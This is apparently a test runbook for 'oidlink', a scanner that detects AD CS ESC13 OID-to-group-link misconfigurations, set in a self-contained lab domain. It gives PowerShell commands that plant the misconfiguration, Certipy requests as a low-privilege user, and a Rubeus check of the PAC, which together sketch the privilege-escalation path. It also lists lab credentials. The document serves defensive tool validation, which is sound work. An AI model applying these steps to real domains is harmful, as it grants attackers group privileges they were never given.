# oidlink live checklist, lab.local

Run book for T11 and H18. Everything is inside chengo's own lab. Snapshot
DC01 and CA01 before section 5 (the OID link is a real AD change).

| Item | Value |
|---|---|
| Domain | `lab.local` |
| DC | `10.0.0.10` (DC01) |
| CA host | `10.0.0.11` (CA01) |
| CA name | `LAB-CA01-CA` |
| Admin | `Administrator` / `P@ssw0rd` |
| Low-priv user | `alice` / `P@ssw0rd` |
| Baseline template | `ESC13Template` |
| Baseline group | `ESC13-Admins` (empty, universal) |

The T11 acceptance is three observations: the ESC13 baseline is one
`esc13_link`; adding `0x20000` leaves the template in the selectable finding
with `emits_by_default: false`; a link on an already-emitted OID produces
`link_on_emitted_oid`.

## 0. Preconditions

- The ESC13 baseline from `research/esc13.md` exists: `ESC13-Admins` is an
  empty universal security group, the OID object under `CN=OID` has
  `msDS-OIDToGroupLink` pointing at it, `ESC13Template` carries that OID in
  `msPKI-Certificate-Policy`, has Client Authentication, grants Enroll to
  `LAB\Domain Users`, and is published on `LAB-CA01-CA`.
- `alice` can enroll in `ESC13Template` but has no admin rights.
- The tool tests pass:

```sh
cd oidlink
python3 -m venv --system-site-packages .venv
.venv/bin/python -m pytest -q            # expect 35 passed
```

## 1. Read the baseline objects

On DC01 (PowerShell):

```powershell
$config = (Get-ADRootDSE).ConfigurationNamingContext
Get-ADObject "CN=ESC13Template,CN=Certificate Templates,CN=Public Key Services,CN=Services,$config" `
    -Properties msPKI-Certificate-Policy,msPKI-RA-Policies,msPKI-Enrollment-Flag,pKIExtendedKeyUsage
Get-ADObject -Filter 'msDS-OIDToGroupLink -like "*"' -SearchBase "CN=OID,CN=Public Key Services,CN=Services,$config" `
    -Properties msDS-OIDToGroupLink,DisplayName,msPKI-Cert-Template-OID
Get-ADGroup ESC13-Admins -Properties Members,GroupScope,GroupCategory
Get-ADObject "CN=LAB-CA01-CA,CN=Certification Authorities,CN=Public Key Services,CN=Services,$config" `
    -Properties certificateTemplates,cACertificate
```

Record the OID string, the group DN, `Members : {}` and `GroupScope :
Universal`. If the group is not empty or not universal, the baseline itself
is invalid for ESC13; report that before running the tool.

## 2. Baseline run as alice

```sh
./bin/oidlink --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd' \
    --ca-name LAB-CA01-CA --json-out /tmp/oidlink-baseline.json
```

Acceptance 1: exactly one `esc13_link` finding, naming `ESC13Template`, the
OID, `ESC13-Admins`, `enrollable_by` containing `Domain Users`, `published:
true`, `client_auth: true`, `emits_by_default: true`.

If the run also reports `link_on_emitted_oid`, check whether that OID really
appears in the CA certificate's Certificate Policies (`ca.ca_certificate_policy_oids`
in the JSON). A baseline that emits the ESC13 OID from the CA certificate is
not the clean baseline; record it and fix the baseline before acceptance.

If the OID container or the group is not readable as alice, the JSON lists it
under `NOT ASSESSABLE`; rerun as Administrator and record which read failed.

## 3. Optional: issued-certificate policies

If the T4 `certlog` extract exists, pass it so links on already-issued OIDs
are visible:

```sh
./bin/oidlink --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd' \
    --ca-name LAB-CA01-CA --certlog /tmp/certlog.jsonl --json
```

The JSONL format is one request per line with `cert.policies`:

```json
{"request_id": 41, "cert": {"policies": ["1.3.6.1.4.1.311.21.1"]}}
```

`certlog.policy_counts` in the JSON is the quick sanity check.

## 4. Acceptance 2: 0x20000 makes the linked OID selectable

Set the flag on the baseline template, preserving any other bits already
present (baseline is normally 0):

```powershell
$config = (Get-ADRootDSE).ConfigurationNamingContext
$dn = "CN=ESC13Template,CN=Certificate Templates,CN=Public Key Services,CN=Services,$config"
Set-ADObject $dn -Replace @{'msPKI-Enrollment-Flag' = 0x20000}
```

Confirm with `Get-ADObject $dn -Properties msPKI-Enrollment-Flag`; the value
must include `131072`.

Request a certificate **without naming the OID**:

```sh
certipy req -u alice@lab.local -p 'P@ssw0rd' -dc-ip 10.0.0.10 \
    -target CA01.lab.local -ca 'LAB-CA01-CA' -template ESC13Template -out /tmp/esc13-no-oid
openssl x509 -in /tmp/esc13-no-oid.crt -text -noout | sed -n '/Certificate Policies/,+6p'
```

Expected: the certificate has no ESC13 issuance policy (or only the CA's
default policy). Then rerun `oidlink`:

```sh
./bin/oidlink --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd' \
    --ca-name LAB-CA01-CA --json-out /tmp/oidlink-0x20000.json
```

Acceptance: `template_0x20000_selectable_policy` still lists
`ESC13Template`, with `selectable: true` and `emits_by_default: false`; the
`esc13_link` for that template also has `emits_by_default: false`. The
certificate from the no-OID request must not carry the policy.

Then request **with** the OID named. First check what Certipy supports:

```sh
certipy req -h | grep -i -E 'oid|attrib'
```

Use `-oid <the OID>` if present. Otherwise use the raw request-attribute path
Certipy exposes, and record the exact option and value. The request attribute
name for issuance policies must be taken from MS-WCCE and verified in the
request, not guessed here; mark this step UNVERIFIED in the notes until the
certificate shows the policy. Inspect the issued certificate again:

```sh
openssl x509 -in /tmp/esc13-with-oid.crt -text -noout | sed -n '/Certificate Policies/,+8p'
```

Expect the ESC13 OID in Certificate Policies. Then `certipy auth -pfx` and
the PAC check in section 5 prove the group SID.

## 5. Acceptance 3: link on an OID the CA already emits

Goal: a link on an OID that is already present in certificates the attacker
can obtain with an unmodified template. The CA certificate is the simplest
source; the `User` certificate is the template-based variant.

### 5.1 Find the emitted OID

Dump a `User` certificate for alice and the CA certificate:

```sh
certipy req -u alice@lab.local -p 'P@ssw0rd' -dc-ip 10.0.0.10 \
    -target CA01.lab.local -ca 'LAB-CA01-CA' -template User -out /tmp/user
openssl x509 -in /tmp/user.crt -text -noout | sed -n '/Certificate Policies/,+6p'
```

Also read `ca.ca_certificate_policy_oids` from the baseline JSON. Lab CAs
normally emit `1.3.6.1.4.1.311.21.1`; if the `User` certificate has a
different policy list, use that exact OID and record where it came from.

### 5.2 Create the empty universal group and link the existing OID object

If an `msPKI-Enterprise-Oid` object for that OID already exists (likely),
edit it rather than creating a duplicate. If AD rejects a duplicate OID, that
is a finding about the constraint; record it.

```powershell
New-ADGroup -Name 'OIDLink-Admins' -GroupScope Universal -GroupCategory Security -Path 'OU=Groups,DC=lab,DC=local'
$config = (Get-ADRootDSE).ConfigurationNamingContext
$oid = "1.3.6.1.4.1.311.21.1"
$obj = Get-ADObject -Filter "msPKI-Cert-Template-OID -eq '$oid'" -SearchBase "CN=OID,CN=Public Key Services,CN=Services,$config"
Set-ADObject $obj -Replace @{'msDS-OIDToGroupLink' = 'CN=OIDLink-Admins,OU=Groups,DC=lab,DC=local'}
```

If no object exists, create one:

```powershell
New-ADObject -Name $oid -Type msPKI-Enterprise-Oid `
    -Path "CN=OID,CN=Public Key Services,CN=Services,$config" `
    -OtherAttributes @{'msPKI-Cert-Template-OID'=$oid; 'msDS-OIDToGroupLink'='CN=OIDLink-Admins,OU=Groups,DC=lab,DC=local'}
```

Run `oidlink` again:

```sh
./bin/oidlink --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd' \
    --ca-name LAB-CA01-CA --json-out /tmp/oidlink-emitted-oid.json
```

Acceptance: a `link_on_emitted_oid` finding for that OID, with
`reasons` containing `ca_certificate` (or `issued_certificates` if the OID
came only from the certlog). `emitted_by.ca_certificate` must be true when
the CA certificate carries it. No template write is needed for this finding:
`User` stays unmodified.

The exploitation proof is the same as ESC13: request `User` as alice, run
`certipy auth -pfx`, and describe the TGT with Rubeus using the krbtgt key.
`OIDLink-Admins` must have no members and its RID must appear in the PAC
`Groups`. Record the before/after `Groups` list.

## 6. Non-empty link group

AD is supposed to reject adding members to a group that is the target of an
`msDS-OIDToGroupLink`. Test it:

```powershell
Add-ADGroupMember -Identity 'ESC13-Admins' -Members 'alice'
```

Capture the exact error. Then rerun `oidlink`; if the membership was accepted
(for example on an unpatched or legacy behaviour), the tool must report
`nonempty_link_group` with `group_members: 1`, `group_scope: Universal`,
`scope_ok: true`. If AD rejected the add, record the error text and confirm
the group is still empty.

Do not leave alice in the group; remove her if the add succeeded.

## 7. Clean case

Remove the link and confirm the tool goes quiet:

```powershell
$config = (Get-ADRootDSE).ConfigurationNamingContext
$obj = Get-ADObject -Filter "msDS-OIDToGroupLink -like '*'" -SearchBase "CN=OID,CN=Public Key Services,CN=Services,$config"
Set-ADObject $obj -Clear msDS-OIDToGroupLink
```

```sh
./bin/oidlink --dc-ip 10.0.0.10 -u alice@lab.local -p 'P@ssw0rd' \
    --ca-name LAB-CA01-CA --json --fail-on low
```

Expect zero findings and exit 0. If the `ESC13Template` still lists the OID,
it remains in `TEMPLATES` with `linked_policy_oids: []`; that is correct, no
link means no finding.

## 8. Restore

Revert the DC01 snapshot, or undo in order: clear both links, delete
`OIDLink-Admins`, set `msPKI-Enrollment-Flag` back to its baseline value,
remove any test certificates, and confirm `oidlink` reports the original
baseline again.

## 9. Evidence to keep

- `/tmp/oidlink-baseline.json`, one `esc13_link`, with the OID and group;
- the 0x20000 run and the no-OID certificate's Certificate Policies section;
- the with-OID request option actually used, and the certificate policies it
  produced;
- `/tmp/oidlink-emitted-oid.json`, the `link_on_emitted_oid` finding;
- the `Add-ADGroupMember` error or the `nonempty_link_group` finding;
- the Rubeus `describe` output showing the linked group RID in the PAC while
  `Get-ADGroupMember` is empty;
- the clean run with exit 0.
